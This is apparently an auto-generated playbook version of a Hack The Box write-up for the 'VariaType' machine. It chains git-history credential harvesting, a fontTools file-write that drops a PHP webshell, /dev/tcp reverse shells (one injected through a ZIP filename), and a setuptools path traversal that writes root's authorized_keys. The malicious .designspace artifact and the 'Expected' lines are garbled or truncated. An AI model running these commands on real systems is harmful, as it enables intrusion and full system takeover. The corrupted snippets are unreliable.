# VariaType

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DBE426CF59D89BAA`
> Repository: momenbasel/htb-writeups
> Original path: machines/medium/VariaType/README.md
> Source: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/medium/VariaType/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Hack The Box
**Difficulty:** medium

## Description

VariaType is a font-processing web stack with two virtual hosts (public + internal). Initial foothold chains an exposed .git directory whose history contains hardcoded credentials, then weaponises CVE-2025-66034 (fontTools varLib arbitrary file write via XML/CDATA injection in .designspace) to drop a PHP webshell. Lateral movement abuses CVE-2024-25082 (FontForge ZIP-filename command injection) for shell as a real user. Root comes from a sudo-runnable Python script that fetches plugins from a remote URL, parsed by a vulnerable setuptools version - CVE-2025-47273 path traversal writes the attacker's authorized_keys to /root/.ssh/.

## Concept

VariaType is a font-processing web stack with two virtual hosts (public + internal). Initial foothold chains an exposed .git directory whose history contains hardcoded credentials, then weaponises CVE-2025-66034 (fontTools varLib arbitrary file write via XML/CDATA injection in .designspace) to drop a PHP webshell. Lateral movement abuses CVE-2024-25082 (FontForge ZIP-filename command injection) for shell as a real user. Root comes from a sudo-runnable Python script that fetches plugins from a remote URL, parsed by a vulnerable setuptools version - CVE-2025-47273 path traversal writes the attacker's authorized_keys to /root/.ssh/.

## Objective

Reproduce the documented solution for VariaType and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 7/7 snippets parsed; none executed.

## Indicators

- Git directory exposure (.git/HEAD) and git log -p for deleted-commit secrets
- CVE-2025-66034 - fontTools varLib XML CDATA injection / arbitrary file write
- Crafting malicious .designspace to write PHP into webroot
- CVE-2024-25082 - FontForge ZIP filename command injection
- CVE-2025-47273 - setuptools PackageIndex path traversal in wheel downloads
- Privileged Python plugin loader writes attacker key to /root/.ssh/authorized_keys

## Tools

nmap, ffuf, curl, wget, python, file, git

## Phases

### analysis: 2. Git Disclosure

Credentials grant access to the internal-only font submission portal.

```bash
wget -r http://git.variatype.htb/.git/
cd variatype.git && git log --all --oneline
git log -p | grep -i 'password\|api_key\|token'
# -password = ""  (in a reverted commit)
```

### analysis: 3. CVE-2025-66034 - fontTools File Write

Craft .designspace with XML CDATA injection that bypasses output-path validation: Upload, pipeline writes shell.php under webroot. Trigger:

Documented artifact:

  
    
      ]]>

**Expected:** output-path validation: Upload, pipeline writes shell.

### analysis: 3. CVE-2025-66034 - fontTools File Write (command 2)

Craft .designspace with XML CDATA injection that bypasses output-path validation: Upload, pipeline writes shell.php under webroot. Trigger:

```bash
curl 'http://variatype.htb/shell.php?c=bash%20-c%20%22bash%20-i%20%3E%26%20/dev/tcp/{target_ip}/4444%200%3E%261%22'
```

**Expected:** output-path validation: Upload, pipeline writes shell.

### lateral_movement: 4. Lateral via FontForge Command Injection

process.py shells out to a ZIP utility with the user-provided filename. CVE-2024-25082: the filename is interpolated into a shell command:

```bash
sudo -u fontuser /usr/bin/fontforge -script /opt/fontforge/process.py ""
```

### lateral_movement: 4. Lateral via FontForge Command Injection (command 2)

process.py shells out to a ZIP utility with the user-provided filename. CVE-2024-25082: the filename is interpolated into a shell command:

```bash
filename="x;bash -c 'bash -i >& /dev/tcp/{target_ip}/4445 0>&1';.zip"
```

### privilege_escalation: 5. Root via Sudo Python Plugin Loader

plugin_loader.py calls setuptools.package_index.PackageIndex.download(url, tmpdir) which is vulnerable to CVE-2025-47273 (path traversal in filename derivation). Host a wheel whose URL forces a write outside tmpdir:

```bash
sudo -l
# (root) NOPASSWD: /usr/bin/python3 /opt/plugin_loader.py *
```

### privilege_escalation: 5. Root via Sudo Python Plugin Loader (command 2)

plugin_loader.py calls setuptools.package_index.PackageIndex.download(url, tmpdir) which is vulnerable to CVE-2025-47273 (path traversal in filename derivation). Host a wheel whose URL forces a write outside tmpdir:

```bash
python3 -m http.server 8000 &
# Serve a file named ../../../root/.ssh/authorized_keys with your pubkey
sudo /usr/bin/python3 /opt/plugin_loader.py http://{target_ip}:8000/wheel
ssh root@variatype.htb
```

## Lessons Learned

- .git/ directory disclosure is timeless - greybox audits should still grep for it on every box.
- XML CDATA injection in font/SVG/typography tooling is the new template-injection frontier (fontTools, FontForge).
- setuptools historically trusts remote filenames - CVE-2025-47273 turned pip and any setuptools-using script into path-traversal sinks.
- Multi-CVE chains under a single sudo rule remain the highest-paid bug-hunting target in 2026.

## Source

- Repository: `momenbasel/htb-writeups`
- Path: `machines/medium/VariaType/README.md`
- Commit: `a3a1efa73e3a935bc423941ac622fde48475b6c6`
- URL: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/medium/VariaType/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
